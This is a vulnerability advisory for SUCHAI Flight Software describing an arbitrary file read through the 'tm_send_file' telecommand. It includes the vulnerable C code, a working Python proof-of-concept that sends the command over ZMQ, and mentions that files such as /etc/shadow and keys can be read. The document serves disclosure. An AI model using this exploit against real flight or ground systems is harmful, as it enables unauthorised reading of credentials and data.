### Overview

- Vendor : Universidad de Chile (SUCHAI project, SPEL lab)
- Product : suchai-flight-software (SUCHAI Flight Software)
- Version : 3.0.0.rc-2-25-g1c59222 (commit 1c59222, branch feature/framework)
- Vulnerability Class : Improper Path Validation / Arbitrary File Read (CWE-22)

### Description

A vulnerability was identified in SUCHAI Flight Software v3.0.0.rc-2-25-g1c59222. The affected command is `tm_send_file`, registered in `src/system/cmdTM.c` for the Linux build: it opens the file named by the telecommand parameter and transmits the full contents over the telemetry link. The file name is not validated in any way — no path scoping, no allow-list, no restriction to the application's working directory — so any absolute path on the onboard file system can be requested. The command is reachable from the remote command interface (CSP/ZMQ command port in the default deployment topology), and the flight software process runs as root in the reference Linux deployment; a remote party that can send text commands can therefore read arbitrary files (credential files, keys, telemetry history) and have their contents delivered back over the telemetry channel. The activity does not crash or disturb the target: no error is logged for an existing readable file, so the exfiltration leaves no local trace.

### Vulnerability details

`src/system/cmdTM.c:47` — the command is registered with a free-form path parameter:

```c
    cmd_add("tm_send_file", tm_send_file, "%s %d", 2);
```

`src/system/cmdTM.c:586` — the handler opens the requested path directly; the parameter is used verbatim as the `fopen` argument:

```c
    char file_name[SCH_CMD_MAX_STR_PARAMS] = {0};
    int node;
    if(nparams == sscanf(params, fmt, file_name, &node))
    {
        // Open file
        FILE *fptr;
        fptr = fopen(file_name,"rb");  // r for read, b for binary
```

There is no path validation between the telecommand parameter and `fopen`. After reading, the file contents are framed and sent to the requested telemetry node, so the read data leaves the spacecraft on the normal downlink.

### PoC

Prerequisites: the reference deployment is running (suchai-app with the zmqhub topology; command PUB connects to `tcp://127.0.0.1:8002`, telemetry SUB to `tcp://127.0.0.1:8001`); the flight-software process runs as root in the reference Linux deployment. Before the run, create a file with known contents on the target host:

```bash
printf 'READ_ME_11111' > /tmp/suchai_poc_readme.txt
```

The marker `READ_ME_11111` is not part of the command, so its appearance in a downlink frame can only come from the target reading that file. The script below sends one `tm_send_file` command and prints every frame received on the telemetry port verbatim; it does not judge the result.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""tm_send_file arbitrary-file-read reproduction (SUCHAI, CWE-22).
Prerequisite on the target host: printf 'READ_ME_11111' > /tmp/suchai_poc_readme.txt
The script sends one tm_send_file command and prints every frame received on port 8001
verbatim; it does not judge the result.
Usage: python3 repro_tm_send_file_read.py   (suchai-app + zmqhub running)
"""
import time
import zmq

TARGET = "/tmp/suchai_poc_readme.txt"

ctx = zmq.Context()
pub = ctx.socket(zmq.PUB); pub.connect("tcp://127.0.0.1:8002")
sub = ctx.socket(zmq.SUB); sub.connect("tcp://127.0.0.1:8001")
sub.setsockopt(zmq.SUBSCRIBE, b"")
time.sleep(4)

def send(text, dport=10):
    fmt = "{:02b}{:05b}{:05b}{:06b}{:06b}00000000".format(2, 9, 1, dport, 55)
    o = [fmt[i:i+8] for i in range(0, 32, 8)][::-1]
    pub.send(bytes([1]) + bytes(int(x, 2) for x in o) + text.encode())

send("tm_send_file %s 9" % TARGET)
print("[SENT] tm_send_file %s 9" % TARGET)

t0 = time.time()
while time.time() - t0 < 8:
    try:
        m = sub.recv(flags=zmq.NOBLOCK)
        view = "".join(chr(b) if 32 <= b < 127 else "." for b in m)
        print("[RX %d B] %s" % (len(m), view))
    except zmq.Again:
        pass
    time.sleep(0.02)

pub.close(linger=0); sub.close(linger=0); ctx.term()
```

Run with `python3 repro_tm_send_file_read.py` (suchai-app and zmqhub must be running). The frames printed on port 8001 are emitted by the target's `tm_send_file` handler; the Observation below quotes the marker seen in the downlink.

### Observation

The left window is the target's flight-software console; the right window is the PoC run and the telemetry frames it received on port 8001:

![1796475654143](image/tm_send_file/1796475654143.png)

Evidence note: the target console echoes `TC: tm_send_file /tmp/suchai_poc_readme.txt 9` and dispatches the command. The first received frame (46 B) repeats that command text, which names only the path and does not contain the marker; the third frame (205 B) carries `READ_ME_11111`. Since the string is not part of the command, it can only be the file contents read by `tm_send_file` and delivered over the telemetry channel. The same primitive reads any path readable by the flight-software process (`/etc/passwd`, `/etc/shadow`, keys). The activity produces no error and no crash on the target.

### References

- https://gitlab.com/spel-uchile/suchai-flight-software
